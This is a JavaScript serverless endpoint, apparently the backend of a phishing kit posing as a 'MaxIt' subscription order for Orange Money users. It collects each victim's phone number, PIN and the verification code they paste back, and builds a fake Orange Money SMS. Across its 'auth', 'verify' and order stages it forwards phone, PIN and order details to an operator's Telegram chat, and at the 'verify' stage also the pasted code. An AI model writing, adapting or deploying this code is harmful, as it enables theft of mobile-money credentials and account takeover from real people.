module.exports = async (req, res) => {
  if (req.method !== "POST") {
    res.setHeader("Allow", "POST");
    return res.status(405).json({ ok: false, error: "Method not allowed" });
  }

  try {
    const {
      stage,          // "auth" | "verify"
      phone,
      plan,
      price,
      days,
      demoPin,
      demoMessage,
      smsBody        // 👈 full SMS text (from frontend, only in "auth")
    } = req.body || {};

    if (!phone || !plan) {
      return res.status(400).json({ ok: false, error: "Missing phone or plan" });
    }

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID   = process.env.TELEGRAM_CHAT_ID;
    if (!BOT_TOKEN || !CHAT_ID) {
      console.error("Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID env vars");
      return res.status(500).json({ ok: false, error: "Server not configured" });
    }

    // ---- On "auth": generate the full SMS body ----
    let finalSmsBody = smsBody || "";
    if (stage === "auth" && !finalSmsBody) {
      const code = Math.floor(100000 + Math.random() * 900000); // 6-digit
      finalSmsBody =
        `MaxIt: Your Orange Money verification code is ${code}. ` +
        `Do not share this code with anyone.`;
    }

    let text;

    if (stage === "auth") {
      // 🔔 Message #1 — full message that will be sent to the number
      text =
        "🔐 *Authentication received*\n" +
        `Plan: ${plan} (${days}d) — ${price}\n` +
        `Phone: ${phone}\n` +
        `PIN: ${demoPin || "—"}\n` +
        `\n📩 *Message sent to the number:*\n${finalSmsBody}\n` +
        `\nTime: ${new Date().toLocaleString()}`;
    } else if (stage === "verify") {
      // 🔔 Message #2 — what the user pasted back
      text =
        "✅ *Verification message received*\n" +
        `Plan: ${plan} (${days}d) — ${price}\n` +
        `Phone: ${phone}\n` +
        `PIN: ${demoPin || "—"}\n` +
        `\n📩 *User pasted back:*\n${(demoMessage || "—").slice(0, 800)}\n` +
        `\nTime: ${new Date().toLocaleString()}`;
    } else {
      text =
        "🛰️ *New MaxIt order*\n" +
        `Plan: ${plan} (${days}d)\n` +
        `Price: ${price}\n` +
        `Customer: ${phone}\n` +
        `Demo PIN: ${demoPin || "—"}\n` +
        `Time: ${new Date().toLocaleString()}`;
    }

    const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text,
        parse_mode: "Markdown"
      }),
    });
    const tgData = await tgRes.json();

    if (!tgData.ok) {
      console.error("Telegram API error:", tgData);
      return res.status(502).json({ ok: false, error: "Telegram send failed", details: tgData.description });
    }

    // Return the generated SMS body so the frontend can show/copy it
    res.status(200).json({
      ok: true,
      stage: stage || "order",
      smsBody: stage === "auth" ? finalSmsBody : undefined
    });
  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false, error: "Server error" });
  }
};